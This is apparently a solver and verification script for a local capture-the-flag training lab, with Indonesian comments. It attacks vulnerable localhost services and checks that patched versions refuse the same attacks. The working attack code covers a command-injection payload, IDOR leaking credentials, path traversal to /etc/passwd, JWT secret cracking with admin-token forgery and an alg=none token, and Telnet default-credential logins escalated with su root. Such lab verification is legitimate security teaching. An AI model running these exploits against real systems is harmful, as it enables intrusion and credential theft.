#!/usr/bin/env python3
"""Verifikasi semua lab cyber-ctf.

Menyerang lab versi vulnerable (harus berhasil),
lalu menyerang versi patched (harus ditolak).

Jalankan lab dulu, lalu:
    python3 solution/solve_all.py

Tanpa argumen = cek semua. Atau: python3 solution/solve_all.py 1 3
"""
import base64
import hashlib
import hmac
import json
import pathlib
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

VULN = {1: "http://127.0.0.1:8001", 2: "http://127.0.0.1:8002",
        3: "http://127.0.0.1:8003", 4: "http://127.0.0.1:8004"}
PATCHED = {1: "http://127.0.0.1:8011", 2: "http://127.0.0.1:8002",
           3: "http://127.0.0.1:8013", 4: "http://127.0.0.1:8014"}
LAB5_VULN = ("127.0.0.1", 8023)
LAB5_PATCHED = ("127.0.0.1", 8024)
LAB5_ADMIN_PASS = "L4b05-Hard3n3d-Str0ng!"

GREEN, RED, DIM, RESET = "\033[32m", "\033[31m", "\033[2m", "\033[0m"
results = []


def check(name, ok, detail=""):
    results.append((name, ok))
    mark = f"{GREEN}PASS{RESET}" if ok else f"{RED}FAIL{RESET}"
    print(f"  [{mark}] {name}" + (f" {DIM}{detail}{RESET}" if detail else ""))


def req(url, data=None, cookie=None, timeout=8):
    body = urllib.parse.urlencode(data).encode() if data else None
    r = urllib.request.Request(url, data=body)
    if cookie:
        r.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), resp.headers
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), e.headers
    except Exception as e:
        return 0, str(e), {}


def get_cookie(headers, *names):
    """Ambil cookie pertama yang cocok dari daftar nama (lab2='sid', lab3='session')."""
    raw = headers.get("Set-Cookie", "") or ""
    names = names or ("session", "sid")
    for part in raw.split(";"):
        k, _, v = part.strip().partition("=")
        if k in names and v:
            return f"{k}={v}"
    return None


def alive(url):
    code, _, _ = req(url, timeout=3)
    return code != 0


# ---------------------------------------------------------------- LAB 1
def lab1():
    print("\nLAB 1 — Command Injection")
    if not alive(VULN[1]):
        print(f"  {DIM}skip: {VULN[1]} tidak jalan{RESET}")
        return
    payload = "hello; cat flag.txt #"
    code, body, _ = req(VULN[1] + "/index.php", {"inputText": payload})
    check("vulnerable: exploit berhasil ambil flag", "FLAG{" in body,
          body[body.find("FLAG{") : body.find("FLAG{") + 30] if "FLAG{" in body else "no flag")

    code, body, _ = req(PATCHED[1] + "/index.php", {"inputText": payload})
    leaked = "FLAG{" in body or "uid=" in body
    check("patched: exploit ditolak", not leaked, f"HTTP {code}")
    check("patched: hash tetap dihitung", len(body) > 0 and code == 200)


# ---------------------------------------------------------------- LAB 2
def lab2():
    print("\nLAB 2 — Client-side Auth Bypass")
    import pathlib

    p = pathlib.Path(__file__).resolve().parent.parent / "labs/02-client-auth-bypass/vulnerable/index.html"
    if p.exists():
        src = p.read_text()
        check("vulnerable: kredensial ada di source", "CREDS" in src)
        check("vulnerable: flag ada di source", "FLAG_CODES" in src)
        codes = src.split("FLAG_CODES = '")[1].split("'")[0]
        flag = "".join(chr(int(n)) for n in codes.split(","))
        check("vulnerable: flag bisa di-decode offline", flag.startswith("FLAG{"), flag)

    if not alive(PATCHED[2]):
        print(f"  {DIM}skip: {VULN[2]} tidak jalan{RESET}")
        return
    code, _, hdrs = req(PATCHED[2] + "/login", {"user": "admin", "pass": "7f3a9c2e1b5d8f4a"})
    ck = get_cookie(hdrs)
    check("patched: login benar -> 303", code == 303, f"HTTP {code}")
    code, body, _ = req(PATCHED[2] + "/dashboard", cookie=ck)
    check("patched: flag hanya setelah login", "FLAG{" in body)
    code, body, _ = req(PATCHED[2] + "/dashboard")
    check("patched: tanpa sesi -> 403", code == 403, f"HTTP {code}")
    code, _, _ = req(PATCHED[2] + "/login", {"user": "admin", "pass": "salah"})
    check("patched: password salah -> 401", code == 401, f"HTTP {code}")


# ---------------------------------------------------------------- LAB 3
def lab3():
    print("\nLAB 3 — IDOR -> Cred Leak -> Path Traversal")
    if not alive(VULN[3]):
        print(f"  {DIM}skip: {VULN[3]} tidak jalan{RESET}")
        return

    # --- vulnerable ---
    code, _, hdrs = req(VULN[3] + "/login", {"username": "guest", "password": "guest2026"})
    ck = get_cookie(hdrs)
    check("vulnerable: login guest", code == 303 and ck is not None, f"HTTP {code}")

    code, body, _ = req(VULN[3] + "/api/ticket/1", cookie=ck)
    check("vulnerable: IDOR baca tiket user lain", code == 200 and "owner_id" in body)

    # cari tiket yang berisi kredensial
    cred = None
    for i in range(0, 12):
        c, b, _ = req(f"{VULN[3]}/api/ticket/{i}", cookie=ck)
        if c == 200 and "admin / " in b:
            cred = b.split("admin / ")[1].split(".")[0].split()[0].strip()
            break
    check("vulnerable: kredensial admin bocor di tiket", cred is not None, cred or "-")

    if cred:
        code, _, hdrs = req(VULN[3] + "/login", {"username": "admin", "password": cred})
        admin_ck = get_cookie(hdrs)
        check("vulnerable: login sebagai admin", code == 303, f"HTTP {code}")
        code, body, _ = req(VULN[3] + "/admin/", cookie=admin_ck)
        check("vulnerable: panel admin terbuka", code == 200 and "log_viewer" in body)
        trav = "/admin/logs?file=" + urllib.parse.quote("../../../../../../etc/passwd", safe="")
        code, body, _ = req(VULN[3] + trav, cookie=admin_ck)
        check("vulnerable: path traversal berhasil", code == 200 and "root:x:0:0" in body, f"HTTP {code}")

    # --- patched ---
    if not alive(PATCHED[3]):
        print(f"  {DIM}skip: {PATCHED[3]} tidak jalan{RESET}")
        return
    code, _, hdrs = req(PATCHED[3] + "/login", {"username": "guest", "password": "guest2026"})
    pck = get_cookie(hdrs)
    code, body, _ = req(PATCHED[3] + "/api/ticket/1", cookie=pck)
    check("patched: IDOR diblok", code == 403, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/api/ticket/3", cookie=pck)
    check("patched: tiket sendiri tetap boleh", code == 200, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/api/users", cookie=pck)
    check("patched: daftar user diblok untuk non-admin", code == 403, f"HTTP {code}")

    code, _, hdrs = req(PATCHED[3] + "/login", {"username": "admin", "password": "Cl3arD3sk_Adm1n_2026"})
    ack = get_cookie(hdrs)
    trav = "/admin/logs?file=" + urllib.parse.quote("../../../../../../etc/passwd", safe="")
    code, body, _ = req(PATCHED[3] + trav, cookie=ack)
    check("patched: traversal diblok", code == 400, f"HTTP {code}")
    code, body, _ = req(PATCHED[3] + "/admin/logs?file=app.log", cookie=ack)
    check("patched: log normal tetap jalan", code == 200, f"HTTP {code}")


# ---------------------------------------------------------------- LAB 4
def _b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def _b64u_dec(txt):
    return base64.urlsafe_b64decode(txt + "=" * (-len(txt) % 4))


def _jwt_sign(secret, signing_input):
    digest = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256).digest()
    return _b64u(digest)


def _jwt_payload(token):
    return json.loads(_b64u_dec(token.split(".")[1]))


def _forge_admin(secret, exp=None):
    header = _b64u(json.dumps({"alg": "HS256", "typ": "JWT"},
                              separators=(",", ":")).encode())
    payload = _b64u(json.dumps(
        {"username": "admin", "role": "admin", "exp": exp or int(time.time()) + 3600},
        separators=(",", ":"),
    ).encode())
    return f"{header}.{payload}.{_jwt_sign(secret, header + '.' + payload)}"


def _crack_jwt_secret(token, words):
    """Coba semua kandidat secret dari wordlist; return secret atau None."""
    header, payload, sig = token.split(".")
    for w in words:
        if hmac.compare_digest(_jwt_sign(w, header + "." + payload), sig):
            return w
    return None


def lab4():
    print("\nLAB 4 — Infiltrator (JWT -> Admin -> SSH -> Root)")
    wordlist = (pathlib.Path(__file__).resolve().parent.parent /
                "labs/04-infiltrator/wordlist.txt")
    words = [w.strip() for w in wordlist.read_text().splitlines() if w.strip()] \
        if wordlist.exists() else []

    # --- vulnerable ---
    if not alive(VULN[4]):
        print(f"  {DIM}skip: {VULN[4]} tidak jalan{RESET}")
    else:
        code, _, hdrs = req(VULN[4] + "/login",
                            {"username": "user", "password": "password123"})
        ck = get_cookie(hdrs, "token")
        check("vulnerable: login user -> cookie JWT", code == 303 and ck is not None,
              f"HTTP {code}")

        if ck:
            tok = ck.split("=", 1)[1]
            try:
                payload = _jwt_payload(tok)
                ok_payload = payload.get("username") == "user" and payload.get("role") == "user"
            except Exception:
                ok_payload = False
            check("vulnerable: payload JWT berisi role=user", ok_payload)

            code, body, _ = req(VULN[4] + "/admin", cookie=ck)
            check("vulnerable: user biasa ditolak di /admin", code == 403, f"HTTP {code}")

            secret = _crack_jwt_secret(tok, words)
            check("vulnerable: secret HS256 bocor dari wordlist", secret is not None,
                  secret or "-")

            if secret:
                forged = _forge_admin(secret)
                code, body, _ = req(VULN[4] + "/admin", cookie="token=" + forged)
                leak = "SSH Access Credentials" in body and "ctf" in body
                check("vulnerable: token admin palsu diterima", code == 200, f"HTTP {code}")
                check("vulnerable: panel admin bocorkan kredensial SSH", leak)

    # --- patched ---
    if not alive(PATCHED[4]):
        print(f"  {DIM}skip: {PATCHED[4]} tidak jalan{RESET}")
        return

    code, _, hdrs = req(PATCHED[4] + "/login",
                        {"username": "user", "password": "password123"})
    pck = get_cookie(hdrs, "token")
    check("patched: login user -> cookie JWT", code == 303 and pck is not None,
          f"HTTP {code}")

    code, body, _ = req(PATCHED[4] + "/admin", cookie=pck)
    check("patched: user biasa ditolak di /admin", code == 403, f"HTTP {code}")

    forged = _forge_admin("!!!secret!!!")
    code, _, _ = req(PATCHED[4] + "/admin", cookie="token=" + forged)
    check("patched: token palsu (secret lama) ditolak", code in (401, 403), f"HTTP {code}")

    if pck:
        ptok = pck.split("=", 1)[1]
        weak = _crack_jwt_secret(ptok, words)
        check("patched: secret tidak ada di wordlist", weak is None, weak or "aman")

        # alg=none: signature kosong
        try:
            hdr = _b64u(json.dumps({"alg": "none", "typ": "JWT"},
                                   separators=(",", ":")).encode())
            pl = _b64u_dec(ptok.split(".")[1])
            none_tok = hdr + "." + _b64u(pl) + "."
            code, _, _ = req(PATCHED[4] + "/admin", cookie="token=" + none_tok)
            check("patched: alg=none ditolak", code in (401, 403), f"HTTP {code}")
        except Exception as e:
            check("patched: alg=none ditolak", False, str(e))


# ---------------------------------------------------------------- LAB 5
class _Telnet:
    """Klien Telnet mini untuk verifikasi Lab 05 (tanpa dependensi)."""
    IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240

    def __init__(self, host, port, timeout=5):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.buf = b""
        self.state = "normal"
        self.closed = False

    def _feed(self, data):
        out = bytearray()
        for b in data:
            if self.state == "normal":
                if b == self.IAC:
                    self.state = "iac"
                else:
                    out.append(b)
            elif self.state == "iac":
                if b == self.IAC:
                    out.append(b)
                    self.state = "normal"
                elif b in (self.WILL, self.WONT, self.DO, self.DONT):
                    self.state = "opt"
                elif b == self.SB:
                    self.state = "sb"
                else:
                    self.state = "normal"
            elif self.state == "opt":
                self.state = "normal"
            elif self.state == "sb":
                if b == self.IAC:
                    self.state = "sb_iac"
            elif self.state == "sb_iac":
                if b == self.SE:
                    self.state = "normal"
                elif b != self.IAC:
                    self.state = "sb"
        self.buf += bytes(out)

    def _recv(self, wait=0.15):
        self.sock.settimeout(wait)
        try:
            data = self.sock.recv(4096)
        except (socket.timeout, TimeoutError):
            return False
        except OSError:
            self.closed = True
            return False
        if not data:
            self.closed = True
            return False
        self._feed(data)
        return True

    def read_until_any(self, markers, timeout=5):
        """Baca sampai salah satu marker muncul; kembalikan (teks, marker)."""
        raw = [(m.encode() if isinstance(m, str) else m, m) for m in markers]
        end = time.time() + timeout
        while time.time() < end and not self.closed:
            hits = [(self.buf.find(mb), m) for mb, m in raw if mb in self.buf]
            if hits:
                idx, marker = min(hits, key=lambda h: (h[0], len(h[1])))
                mb = marker.encode() if isinstance(marker, str) else marker
                cut = idx + len(mb)
                out, self.buf = self.buf[:cut], self.buf[cut:]
                return out.decode("utf-8", "replace"), marker
            self._recv(0.15)
        hits = [(self.buf.find(mb), m) for mb, m in raw if mb in self.buf]
        if hits:
            idx, marker = min(hits, key=lambda h: (h[0], len(h[1])))
            mb = marker.encode() if isinstance(marker, str) else marker
            cut = idx + len(mb)
            out, self.buf = self.buf[:cut], self.buf[cut:]
            return out.decode("utf-8", "replace"), marker
        out, self.buf = self.buf, b""
        return out.decode("utf-8", "replace"), None

    def read_until(self, marker, timeout=5):
        text, found = self.read_until_any([marker], timeout)
        return text, found == marker

    def send(self, text):
        self.sock.sendall(text.encode("utf-8", "replace"))

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def _telnet_probe(host, port):
    """Cek port Telnet hidup dan menampilkan prompt login."""
    try:
        c = _Telnet(host, port, timeout=3)
        banner, ok = c.read_until("login: ", timeout=4)
        c.close()
        return ok, banner
    except OSError:
        return False, ""


def _telnet_login(port, user, password):
    """Login Telnet. Return (client, teks, berhasil)."""
    try:
        c = _Telnet("127.0.0.1", port, timeout=4)
    except OSError as e:
        return None, str(e), False
    banner, m = c.read_until_any(["login: ", "Too many"], timeout=4)
    if m != "login: ":
        c.close()
        return None, banner, False
    c.send(user + "\r\n")
    _, m = c.read_until_any(["Password: "], timeout=3)
    if m != "Password: ":
        c.close()
        return None, banner, False
    c.send(password + "\r\n")
    text, m = c.read_until_any(["$ ", "# ", "Login incorrect",
                                "Too many failed login attempts"], timeout=4)
    if m in ("$ ", "# "):
        return c, banner + text, True
    c.close()
    return None, banner + text, False


def _telnet_run(c, cmd, prompt="$ ", timeout=4):
    c.send(cmd + "\r\n")
    text, _ = c.read_until(prompt, timeout=timeout)
    return text


def _telnet_su(c, password, cur_prompt="$ ", new_prompt="# ", target="root"):
    """Jalankan `su <target>` lalu kirim password. Return (berhasil, teks)."""
    c.send(f"su {target}\r\n")
    _, m = c.read_until_any(["Password: "], timeout=3)
    if m != "Password: ":
        return False, "prompt Password tidak muncul"
    c.send(password + "\r\n")
    text, m = c.read_until_any([new_prompt, "su: Authentication failure"], timeout=4)
    if m == new_prompt:
        return True, text
    if m == "su: Authentication failure":
        tail, _ = c.read_until(cur_prompt, timeout=2)
        return False, text + tail
    return False, text


def lab5():
    print("\nLAB 5 — Nmap Commands: Telnet Weak Creds -> su root")
    vhost, vport = LAB5_VULN
    phost, pport = LAB5_PATCHED

    # --- vulnerable ---
    up, _ = _telnet_probe(vhost, vport)
    if not up:
        print(f"  {DIM}skip: telnet://{vhost}:{vport} tidak jalan{RESET}")
    else:
        check("vulnerable: port 8023 terbuka & menampilkan prompt login", True,
              "telnet")

        c, _, logged = _telnet_login(vport, "user", "user")
        check("vulnerable: login user/user berhasil (kredensial default)", logged)

        if c:
            out = _telnet_run(c, "cat /home/user/flag-user.txt", "$ ")
            fu = out.split("FLAG{")[1].split("}")[0] if "FLAG{" in out else ""
            check("vulnerable: flag user terbaca di /home/user/flag-user.txt",
                  "FLAG{" in out, f"FLAG{{{fu}}}" if fu else "no flag")

            out = _telnet_run(c, "cat /root/flag-root-lab05.txt 2>/dev/null", "$ ")
            check("vulnerable: user biasa tidak bisa baca flag root",
                  "FLAG{" not in out)

            ok_su, _ = _telnet_su(c, "root", "$ ", "# ")
            check("vulnerable: su root menerima password default 'root'", ok_su)

            if ok_su:
                out = _telnet_run(c, "cat /root/flag-root-lab05.txt", "# ")
                fr = out.split("FLAG{")[1].split("}")[0] if "FLAG{" in out else ""
                check("vulnerable: flag root terbaca setelah su root",
                      "FLAG{" in out, f"FLAG{{{fr}}}" if fr else "no flag")

                out = _telnet_run(c, 'find / -type f -name "flag*" 2>/dev/null', "# ")
                both = ("/home/user/flag-user.txt" in out
                        and "/root/flag-root-lab05.txt" in out)
                check("vulnerable: find menemukan kedua file flag", both)
            else:
                check("vulnerable: flag root terbaca setelah su root", False,
                      "su gagal")
                check("vulnerable: find menemukan kedua file flag", False,
                      "su gagal")
            c.close()
        else:
            for name in (
                "vulnerable: flag user terbaca di /home/user/flag-user.txt",
                "vulnerable: user biasa tidak bisa baca flag root",
                "vulnerable: su root menerima password default 'root'",
                "vulnerable: flag root terbaca setelah su root",
                "vulnerable: find menemukan kedua file flag",
            ):
                check(name, False, "login user gagal")

    # --- patched ---
    up, _ = _telnet_probe(phost, pport)
    if not up:
        print(f"  {DIM}skip: telnet://{phost}:{pport} tidak jalan{RESET}")
        return

    _, text, logged = _telnet_login(pport, "user", "user")
    check("patched: login user/user ditolak",
          not logged and "Login incorrect" in text)

    _, text, logged = _telnet_login(pport, "root", "root")
    check("patched: login root/root ditolak",
          not logged and "Login incorrect" in text)

    c, _, logged = _telnet_login(pport, "admin", LAB5_ADMIN_PASS)
    check("patched: kredensial kuat admin diterima", logged)

    if c:
        ok_su, text = _telnet_su(c, "root", "$ ", "# ")
        check("patched: su root dengan password 'root' ditolak",
              not ok_su and "Authentication failure" in text)

        out1 = _telnet_run(c, "cat /home/user/flag-user.txt", "$ ")
        out2 = _telnet_run(c, "cat /root/flag-root-lab05.txt", "$ ")
        combined = out1 + out2
        check("patched: admin tidak bisa baca flag user maupun root",
              "FLAG{" not in combined and "Permission denied" in combined)
        c.close()
    else:
        check("patched: su root dengan password 'root' ditolak", False,
              "login admin gagal")
        check("patched: admin tidak bisa baca flag user maupun root", False,
              "login admin gagal")


def main():
    which = [int(a) for a in sys.argv[1:]] or [1, 2, 3, 4, 5]
    print("Verifikasi lab cyber-ctf" + "\n" + "=" * 52)
    t0 = time.time()
    for n in which:
        {1: lab1, 2: lab2, 3: lab3, 4: lab4, 5: lab5}[n]()
    ok = sum(1 for _, o in results if o)
    tot = len(results)
    print("\n" + "=" * 52)
    print(f"{ok}/{tot} cek lolos  ({time.time() - t0:.1f}s)")
    return 0 if ok == tot else 1


if __name__ == "__main__":
    sys.exit(main())
